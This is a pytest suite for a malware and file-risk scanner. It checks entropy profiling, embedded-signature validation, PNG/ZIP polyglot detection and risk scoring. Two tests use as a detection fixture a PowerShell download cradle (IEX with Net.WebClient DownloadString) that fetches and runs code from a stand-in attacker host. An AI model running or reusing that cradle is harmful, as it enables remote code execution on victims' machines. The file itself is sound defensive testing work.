"""Phase 1-2 tests: shared ByteMap profile, evidence graph and risk output."""

from __future__ import annotations

import base64
import json
import random
from pathlib import Path

import rattlescan.analysis.profile as profile_mod
from conftest import make_pdf, make_png, make_zip
from rattlescan.analysis.profile import build_profile, get_profile
from rattlescan.analysis.risk import Evidence, assess_evidence
from rattlescan.cli import main
from rattlescan.context import ScanContext, ScanOptions
from rattlescan.scanner import scan_path


def _risk_labels(report) -> dict[str, object]:
    section = report.get_section("Risk Assessment")
    assert section is not None
    return {item.label: item.value for item in section.items}


def _risk_score(report) -> int:
    labels = _risk_labels(report)
    return int(str(labels["Risk Score"]).split("/", 1)[0])


def _scan(path: Path, *, explain: bool = False):
    return scan_path(
        path,
        ScanOptions(plugins=False, use_external_tools=False, explain=explain),
    )


def test_profile_classifies_text_random_and_encoded(tmp_path: Path) -> None:
    text = tmp_path / "text.txt"
    text.write_text("The quick brown fox jumps over the lazy dog.\n" * 3000, encoding="utf-8")
    profile = build_profile(text)
    assert profile.error is None
    assert profile.analyzed == text.stat().st_size
    assert profile.printable_ratio > 0.95
    assert profile.segments_by_class().get("text", 0) == profile.analyzed
    assert profile.chunk_count >= 1
    assert profile.trailing is None
    assert profile.to_dict()["classes"]["text"] == profile.analyzed

    # Deterministic content hashes for unchanged content.
    again = build_profile(text)
    assert [chunk.digest for chunk in profile.chunks] == [chunk.digest for chunk in again.chunks]

    rng = random.Random(42)
    random_file = tmp_path / "random.bin"
    random_file.write_bytes(rng.randbytes(300_000))
    random_profile = build_profile(random_file)
    assert random_profile.segments_by_class().get("opaque", 0) > 250_000
    assert random_profile.entropy > 7.8
    assert random_profile.compressibility > 0.95

    command = "IEX (New-Object Net.WebClient).DownloadString('http://evil.example.com')"
    encoded = base64.b64encode(command.encode("utf-16-le")) * 20
    b64_file = tmp_path / "encoded.txt"
    b64_file.write_bytes(encoded)
    b64_profile = build_profile(b64_file)
    assert b64_profile.segments_by_class().get("encoded-text", 0) == b64_profile.analyzed
    assert b64_profile.encoded_samples


def test_profile_validation_rejects_random_byte_signature_collisions(tmp_path: Path) -> None:
    decoy = tmp_path / "decoy.bin"
    # Looks like an ELF magic at offset 16, but the ELF header fields are invalid.
    decoy.write_bytes(b"x" * 16 + b"\x7fELF" + b"\x00\x00\x00\x00" * 16)
    profile = build_profile(decoy)
    assert all(not label.startswith("ELF") for _, label in profile.embedded)

    real_elf = tmp_path / "real.bin"
    header = bytearray(64)
    header[:4] = b"\x7fELF"
    header[4] = 2
    header[5] = 1
    header[6] = 1
    real_elf.write_bytes(b"prefix" * 4 + bytes(header))
    profile = build_profile(real_elf)
    assert any(label == "ELF executable" and offset == 24 for offset, label in profile.embedded)


def test_profile_detects_trailing_payload_and_ignores_pdf_whitespace(tmp_path: Path) -> None:
    pdf = tmp_path / "clean.pdf"
    make_pdf(pdf)
    pdf_profile = build_profile(pdf, format_id="pdf")
    assert pdf_profile.trailing is None

    png = tmp_path / "polyglot.png"
    make_png(png)
    original_size = png.stat().st_size
    archive = make_zip(tmp_path / "payload.zip")
    png.write_bytes(png.read_bytes() + archive.read_bytes())
    profile = build_profile(png, format_id="png")
    assert profile.trailing is not None
    count, description = profile.trailing
    assert count == archive.stat().st_size
    assert "PNG IEND" in description
    assert any(
        offset == original_size and label == "ZIP archive" for offset, label in profile.embedded
    )


def test_profile_is_built_once_and_shared(tmp_path: Path, monkeypatch) -> None:
    target = tmp_path / "sample.txt"
    target.write_text("hello world\n" * 1000, encoding="utf-8")
    calls = 0
    original = profile_mod.build_profile

    def counting_build(*args, **kwargs):
        nonlocal calls
        calls += 1
        return original(*args, **kwargs)

    monkeypatch.setattr(profile_mod, "build_profile", counting_build)
    ctx = ScanContext(options=ScanOptions(plugins=False))
    first = get_profile(target, ctx)
    assert get_profile(target, ctx) is first
    assert calls == 1

    calls = 0
    report = scan_path(target, ScanOptions(plugins=False, use_external_tools=False))
    assert calls == 1
    assert report.get_section("Risk Assessment") is not None
    assert report.get_section("Entropy Analysis") is not None


def test_risk_scoring_caps_categories_dedupes_and_ranks(tmp_path: Path) -> None:
    assessment = assess_evidence([])
    assert (assessment.score, assessment.level, assessment.confidence) == (0, "minimal", 0.0)

    duplicated = Evidence(
        "same.rule", "Same", "detail", "entropy", weight=10.0, confidence=1.0, source="test"
    )
    assessment = assess_evidence([duplicated, duplicated])
    assert len(assessment.evidence) == 1
    # Entropy category is capped at 3.0 points.
    assert assessment.category_totals["entropy"] == 3.0
    assert assessment.score == 45

    strong = [
        Evidence(
            "archive.traversal", "Path traversal", "../../x", "archive", weight=4.8, confidence=0.95
        ),
        Evidence(
            "office.vba-macros", "Macro", "vbaProject.bin", "document", weight=4.8, confidence=0.9
        ),
    ]
    combined = assess_evidence(strong)
    assert combined.score > assessment.score
    assert combined.level in {"suspicious", "high-risk"}
    assert combined.confidence > 0.5
    assert combined.top_reasons


def test_clean_pdf_and_random_binary_are_not_high_risk(tmp_path: Path) -> None:
    pdf = tmp_path / "clean.pdf"
    make_pdf(pdf)
    pdf_report = _scan(pdf)
    assert _risk_score(pdf_report) < 12
    assert _risk_labels(pdf_report)["Verdict"] == "minimal"

    random_file = tmp_path / "random.bin"
    random_file.write_bytes(random.Random(7).randbytes(300_000))
    random_report = _scan(random_file)
    labels = _risk_labels(random_report)
    assert _risk_score(random_report) < 12
    assert labels["Verdict"] == "minimal"


def test_dangerous_archive_macro_and_polyglot_get_evidence(
    tmp_path: Path, sample_dir: Path
) -> None:
    archive_report = _scan(sample_dir / "archive.zip")
    labels = _risk_labels(archive_report)
    assert _risk_score(archive_report) >= 55
    assert labels["Verdict"] == "high-risk"

    macro_report = _scan(sample_dir / "doc.docx", explain=True)
    assert _risk_score(macro_report) >= 55
    document = macro_report.get_section("Risk Assessment")
    assert document is not None
    evidence_labels = [item.label for item in document.items if item.label.startswith("Evidence:")]
    assert "Evidence: office.vba-macros" in evidence_labels

    polyglot = tmp_path / "polyglot.png"
    make_png(polyglot)
    polyglot.write_bytes(polyglot.read_bytes() + make_zip(tmp_path / "hidden.zip").read_bytes())
    report = _scan(polyglot, explain=True)
    section = report.get_section("Risk Assessment")
    assert section is not None
    assert _risk_score(report) >= 55
    labels = {item.label for item in section.items}
    assert "ByteMap Segments" in labels
    assert "Evidence: structure.trailing-data" in labels
    assert "Evidence: structure.trailing-payload" in labels
    assert "Evidence: structure.embedded-container" in labels


def test_encoded_script_is_decoded_and_flagged(tmp_path: Path) -> None:
    command = "IEX (New-Object Net.WebClient).DownloadString('http://evil.example.com')"
    encoded = base64.b64encode(command.encode("utf-16-le")) * 20
    target = tmp_path / "encoded.txt"
    target.write_bytes(encoded)
    report = _scan(target, explain=True)
    section = report.get_section("Risk Assessment")
    assert section is not None
    labels = {item.label for item in section.items}
    assert "Evidence: script.encoded-payload" in labels
    assert _risk_score(report) >= 30


def test_scan_explain_cli_output_and_legacy_flag(tmp_path: Path, capsys) -> None:
    png = tmp_path / "polyglot.png"
    make_png(png)
    png.write_bytes(png.read_bytes() + make_zip(tmp_path / "hidden.zip").read_bytes())
    assert main(["scan", str(png), "--json", "--no-plugins"]) == 0
    plain = json.loads(capsys.readouterr().out)
    risk = next(section for section in plain["sections"] if section["name"] == "Risk Assessment")
    plain_labels = {item["label"] for item in risk["items"]}
    assert "Top Reasons" in plain_labels
    assert "ByteMap Segments" not in plain_labels

    assert main(["scan", str(png), "--json", "--explain", "--no-plugins"]) == 0
    explained = json.loads(capsys.readouterr().out)
    risk = next(
        section for section in explained["sections"] if section["name"] == "Risk Assessment"
    )
    explained_labels = {item["label"] for item in risk["items"]}
    assert "ByteMap Segments" in explained_labels
    assert any(label.startswith("Evidence:") for label in explained_labels)
